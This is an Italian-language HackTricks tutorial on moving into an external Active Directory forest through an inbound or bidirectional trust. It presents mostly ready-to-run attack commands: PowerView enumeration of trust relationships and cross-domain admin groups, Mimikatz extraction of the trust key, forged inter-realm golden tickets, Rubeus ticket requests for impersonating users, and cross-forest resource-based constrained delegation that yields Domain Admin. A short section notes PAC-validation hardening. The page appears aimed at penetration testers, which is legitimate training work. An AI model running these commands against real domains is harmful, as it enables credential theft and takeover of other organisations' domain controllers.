# <span class="translation-source-anchor" id="external-forest-domain---oneway-inbound-or-bidirectional"></span>Dominio di foresta esterno - unidirezionale (in ingresso) o bidirezionale

{{#include ../../banners/hacktricks-training.md}}

In questo scenario un dominio esterno si fida di te (oppure entrambi si fidano l’uno dell’altro), quindi puoi ottenere un certo livello di accesso al suo interno.

## <span class="translation-source-anchor" id="enumeration"></span>Ricognizione

Per prima cosa, devi **enumerare** la **relazione di trust**:

```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM

# Get name of DC of the other domain
Get-DomainComputer -Domain domain.external -Properties DNSHostName
dnshostname
-----------
dc.domain.external

# Groups that contain users outside of its domain and return its members
Get-DomainForeignGroupMember -Domain domain.external
GroupDomain             : domain.external
GroupName               : Administrators
GroupDistinguishedName  : CN=Administrators,CN=Builtin,DC=domain,DC=external
MemberDomain            : domain.external
MemberName              : S-1-5-21-3263068140-2042698922-2891547269-1133
MemberDistinguishedName : CN=S-1-5-21-3263068140-2042698922-2891547269-1133,CN=ForeignSecurityPrincipals,DC=domain,
                          DC=external

# Get name of the principal in the current domain member of the cross-domain group
ConvertFrom-SID S-1-5-21-3263068140-2042698922-2891547269-1133
DEV\External Admins

# Get members of the cros-domain group
Get-DomainGroupMember -Identity "External Admins" | select MemberName
MemberName
----------
crossuser

# Lets list groups members
## Check how the "External Admins" is part of the Administrators group in that DC
Get-NetLocalGroupMember -ComputerName dc.domain.external
ComputerName : dc.domain.external
GroupName    : Administrators
MemberName   : SUB\External Admins
SID          : S-1-5-21-3263068140-2042698922-2891547269-1133
IsGroup      : True
IsDomain     : True

# You may also enumerate where foreign groups and/or users have been assigned
# local admin access via Restricted Group by enumerating the GPOs in the foreign domain.

# Additional trust hygiene checks (AD RSAT / AD module)
Get-ADTrust -Identity domain.external -Properties SelectiveAuthentication,SIDFilteringQuarantined,SIDFilteringForestAware,TGTDelegation,ForestTransitive
```

> `SelectiveAuthentication`/`SIDFiltering*` consentono di capire rapidamente se è probabile che gli attacchi cross-forest (RBCD, SIDHistory) funzionino senza prerequisiti aggiuntivi.<sup>[[2]](#references)</sup>

Nell’enumerazione precedente è stato rilevato che l’utente **`crossuser`** appartiene al gruppo **`External Admins`** , che dispone di **accesso amministrativo** nel **DC del dominio esterno**.

## <span class="translation-source-anchor" id="initial-access"></span>Accesso iniziale

Se non **riuscissi** a trovare alcun accesso **speciale** del tuo utente nell’altro dominio, puoi comunque tornare alla metodologia AD e provare a **ottenere privilegi più elevati partendo da un utente non privilegiato** (ad esempio con il kerberoasting):

Puoi usare le **funzioni di Powerview** per **enumerare** l’**altro dominio** usando il parametro `-Domain`, ad esempio:

```bash
Get-DomainUser -SPN -Domain domain_name.local | select SamAccountName
```


{{#ref}}
./
{{#endref}}

## <span class="translation-source-anchor" id="impersonation"></span>Impersonificazione

### <span class="translation-source-anchor" id="logging-in"></span>Accesso

Usando un metodo standard con le credenziali degli utenti che hanno accesso al dominio esterno, dovresti riuscire ad accedere:

```bash
Enter-PSSession -ComputerName dc.external_domain.local -Credential domain\administrator
```

### <span class="translation-source-anchor" id="sid-history-abuse"></span>Abuso della cronologia dei SID

Potresti anche abusare della [**cronologia dei SID**](sid-history-injection.md) attraverso un trust tra foreste.

Se un utente viene migrato **da una foresta a un’altra** e **il SID Filtering non è abilitato**, diventa possibile **aggiungere un SID dell’altra foresta**, e questo **SID** verrà **aggiunto** al **token dell’utente** al momento dell’autenticazione **attraverso il trust**.

> [!WARNING]
> Come promemoria, puoi ottenere la chiave di firma con
>
> ```bash
> Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.domain.local
> ```

Potresti **firmare con** la chiave **trusted** un **TGT che impersona** l’utente del dominio corrente.

```bash
# Get a TGT for the cross-domain privileged user to the other domain
Invoke-Mimikatz -Command '"kerberos::golden /user:<username> /domain:<current domain> /SID:<current domain SID> /rc4:<trusted key> /target:<external.domain> /ticket:C:\path\save\ticket.kirbi"'

# Use this inter-realm TGT to request a TGS in the target domain to access the CIFS service of the DC
## We are asking to access CIFS of the external DC because in the enumeration we show the group was part of the local administrators group
Rubeus.exe asktgs /service:cifs/dc.domain.external /domain:dc.domain.external /dc:dc.domain.external /ticket:C:\path\save\ticket.kirbi /nowrap

# Now you have a TGS to access the CIFS service of the domain controller
```

### <span class="translation-source-anchor" id="full-way-impersonating-the-user"></span>Procedura completa per impersonare l’utente

```bash
# Get a TGT of the user with cross-domain permissions
Rubeus.exe asktgt /user:crossuser /domain:sub.domain.local /aes256:70a673fa756d60241bd74ca64498701dbb0ef9c5fa3a93fe4918910691647d80 /opsec /nowrap

# Get a TGT from the current domain for the target domain for the user
Rubeus.exe asktgs /service:krbtgt/domain.external /domain:sub.domain.local /dc:dc.sub.domain.local /ticket:doIFdD[...snip...]MuSU8= /nowrap

# Use this inter-realm TGT to request a TGS in the target domain to access the CIFS service of the DC
## We are asking to access CIFS of the external DC because in the enumeration we show the group was part of the local administrators group
Rubeus.exe asktgs /service:cifs/dc.domain.external /domain:dc.domain.external /dc:dc.domain.external /ticket:doIFMT[...snip...]5BTA== /nowrap

# Now you have a TGS to access the CIFS service of the domain controller
```

### <span class="translation-source-anchor" id="cross-forest-rbcd-when-you-control-a-machine-account-in-the-trusting-forest-no-sid-filtering--selective-auth"></span>RBCD cross-forest quando controlli un account macchina nella foresta che si fida (senza SID filtering / autenticazione selettiva)

Se la tua entità esterna (FSP) ti consente di appartenere a un gruppo che può scrivere oggetti computer nella foresta che si fida (ad es. `Account Operators` o un gruppo di provisioning personalizzato), puoi configurare la **delegazione vincolata basata sulle risorse** su un host di destinazione di quella foresta e impersonare qualsiasi utente al suo interno:

```bash
# 1) From the trusted domain, create or compromise a machine account (MYLAB$) you control
# 2) In the trusting forest (domain.external), set msDS-AllowedToAct on the target host for that account
Set-ADComputer -Identity victim-host$ -PrincipalsAllowedToDelegateToAccount MYLAB$
# or with PowerView
Set-DomainObject victim-host$ -Set @{'msds-allowedtoactonbehalfofotheridentity'=$sidbytes_of_MYLAB}

# 3) Use the inter-forest TGT to perform S4U to victim-host$ and get a CIFS ticket as DA of the trusting forest
Rubeus.exe s4u /ticket:interrealm_tgt.kirbi /impersonate:EXTERNAL\Administrator /target:victim-host.domain.external /protocol:rpc
```

Funziona solo quando **SelectiveAuthentication è disabilitato** e il **SID filtering** non elimina il SID che controlli. È una rapida via di movimento laterale che evita la falsificazione di SIDHistory e spesso viene trascurata nelle verifiche dei trust.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="pac-validation-hardening"></span>Rafforzamento della convalida PAC

Gli aggiornamenti della convalida della firma PAC per **CVE-2024-26248**/**CVE-2024-29056** impongono la firma dei ticket tra foreste. In **modalità compatibilità**, i percorsi PAC/SIDHistory/S4U contraffatti tra realm possono ancora funzionare sui controller di dominio non aggiornati. In **modalità di applicazione**, i dati PAC non firmati o manomessi che attraversano una relazione di trust tra foreste vengono rifiutati, a meno che tu non disponga anche della chiave di trust della foresta di destinazione. Le impostazioni di override del Registro (`PacSignatureValidationLevel`, `CrossDomainFilteringLevel`) possono indebolire questa protezione finché rimangono disponibili.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Microsoft KB5037754: cambios en la validación de PAC para CVE-2024-26248 y CVE-2024-29056](https://support.microsoft.com/en-au/topic/how-to-manage-pac-validation-changes-related-to-cve-2024-26248-and-cve-2024-29056-6e661d4f-799a-4217-b948-be0a1943fef1)
- [2] [Specifica MS-PAC – dettagli sul filtraggio dei SID e sulla trasformazione delle attestazioni](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/55fc19f2-55ba-4251-8a6a-103dd7c66280)

{{#include ../../banners/hacktricks-training.md}}
